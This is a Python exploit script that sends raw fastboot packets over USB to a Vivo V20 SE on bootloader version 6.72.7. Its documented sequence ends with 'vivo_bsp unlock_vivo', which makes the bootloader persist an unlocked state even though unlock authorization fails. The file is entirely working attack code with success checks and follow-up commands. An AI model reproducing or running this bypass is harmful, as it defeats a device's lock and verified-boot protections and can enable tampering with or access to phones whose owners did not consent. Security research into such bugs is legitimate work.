#!/usr/bin/env python3
"""
Trigger the unlock bug in the Vivo V20 SE 6.72.7 ABL over raw USB.

Target: fastboot interface VID 0x18d1 / PID 0xd00d (Android bootloader).
Tested sequence (raw fastboot USB packets, no fastboot binary involved):

    getvar:has-slot:vendor
    getvar:max-download-size
    getvar:is-logical:vendor
    download:400
    1024 zero bytes
    flash:vendor
    vivo_bsp unlock_vivo

On the vulnerable 6.72.7 ABL the last command replies
"OKAY rebooting bootloader" even though the unlock authorization failed.
The unlock flags are persisted; after "fastboot reboot bootloader" the
variable "unlocked" reads "yes".

Requires: pip install pyusb, plus a libusb-1.0 backend visible to pyusb.
On Windows, if pyusb cannot find libusb-1.0.dll, pass --libusb PATH
(for example the libusb-1.0.dll shipped with scrcpy, or one installed
with Zadig / pip).
"""
import argparse
import sys
import time

import usb.core
import usb.util
import usb.backend.libusb1 as libusb1

VID = 0x18D1
PID = 0xD00D
OUT_EP = 0x01
IN_EP = 0x81
DRAIN_TIMEOUT_MS = 1500
REPLY_TIMEOUT_MS = 3000
DATA_TIMEOUT_MS = 10000


def read_all(dev, timeout=REPLY_TIMEOUT_MS, quiet=False):
    """Read packets until a fastboot status packet (OKAY/FAIL/DATA) or timeout."""
    packets = []
    deadline_fallback = 5
    while True:
        try:
            raw = bytes(dev.read(IN_EP, 4096, timeout))
        except usb.core.USBTimeoutError:
            break
        except usb.core.USBError as err:
            msg = str(err).lower()
            if "timed out" in msg or "timeout" in msg:
                break
            raise
        packets.append(raw)
        if not quiet:
            print("  IN  %r" % raw[:160], flush=True)
        if raw[:4] in (b"OKAY", b"FAIL", b"DATA"):
            break
        deadline_fallback -= 1
        if deadline_fallback <= 0:
            break
    return packets


def send(dev, cmd, read=True, timeout=REPLY_TIMEOUT_MS, quiet=False):
    if isinstance(cmd, str):
        cmd = cmd.encode("ascii")
    written = dev.write(OUT_EP, cmd, timeout)
    if not quiet:
        print("  OUT %r (len=%d)" % (cmd[:64], written), flush=True)
    if read:
        return read_all(dev, timeout=timeout, quiet=quiet)
    return []


def main():
    ap = argparse.ArgumentParser(
        description="Trigger the Vivo V20 SE 6.72.7 ABL unlock bug over raw USB.")
    ap.add_argument("--libusb", metavar="DLL",
                    help="path to libusb-1.0 shared library (optional; Windows may need it)")
    ap.add_argument("--size", type=lambda s: int(s, 0), default=1024,
                    help="download size in bytes (default 1024 = 0x400)")
    args = ap.parse_args()

    if args.size != 1024:
        print("WARNING: the exploit was verified with --size 1024 (0x400).", flush=True)

    backend = None
    if args.libusb:
        backend = libusb1.get_backend(find_library=lambda _name: args.libusb)
        if backend is None:
            print("ERROR: could not load libusb from %s" % args.libusb)
            return 1

    dev = usb.core.find(idVendor=VID, idProduct=PID, backend=backend)
    if dev is None:
        print("ERROR: fastboot USB device 18d1:d00d not found.")
        print("       Boot the phone into fastboot (Vol Down + Power) and make sure")
        print("       no fastboot/adb process is holding the interface.")
        return 1

    print("Found fastboot device, claiming interface...", flush=True)
    try:
        dev.set_configuration()
    except Exception as err:  # already configured
        print("  set_configuration: %s" % err)
    try:
        usb.util.claim_interface(dev, 0)
    except Exception as err:
        print("  claim_interface: %s" % err)
    for ep in (IN_EP, OUT_EP):
        try:
            dev.clear_halt(ep)
        except Exception as err:
            print("  clear_halt 0x%02x: %s" % (ep, err))

    # Drain any stale packets / pending status.
    read_all(dev, timeout=300, quiet=True)

    print("[1/5] fastboot variables", flush=True)
    send(dev, "getvar:has-slot:vendor")
    send(dev, "getvar:max-download-size")
    send(dev, "getvar:is-logical:vendor")

    print("[2/5] download:%x (%d bytes)" % (args.size, args.size), flush=True)
    send(dev, "download:%x" % args.size)

    print("[3/5] sending %d zero bytes" % args.size, flush=True)
    data = b"\x00" * args.size
    off = 0
    while off < len(data):
        chunk = data[off:off + 16384]
        dev.write(OUT_EP, chunk, 5000)
        off += len(chunk)
    read_all(dev, timeout=DATA_TIMEOUT_MS)

    print("[4/5] flash:vendor (expected to fail while the bootloader is locked)", flush=True)
    send(dev, "flash:vendor")

    print("[5/5] vivo_bsp unlock_vivo", flush=True)
    reply = send(dev, "vivo_bsp unlock_vivo")
    ok = any(p[:4] == b"OKAY" for p in reply)

    # Give the ABL time to emit any final packets.
    for _ in range(3):
        extra = read_all(dev, timeout=500)
        if not extra:
            break

    if ok:
        print()
        print("SUCCESS: the ABL replied OKAY to vivo_bsp unlock_vivo.")
        print("Next steps:")
        print("  fastboot reboot bootloader")
        print("  fastboot getvar unlocked        # expect: unlocked: yes")
        print("  fastboot oem device-info        # expect: Device unlocked: true")
        return 0

    print()
    print("FAILED: no OKAY reply from vivo_bsp unlock_vivo.")
    print("Check that you are on the 6.72.7 ABL and that the device is in fastboot.")
    return 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except usb.core.USBError as err:
        print("USB error: %s" % err)
        sys.exit(1)
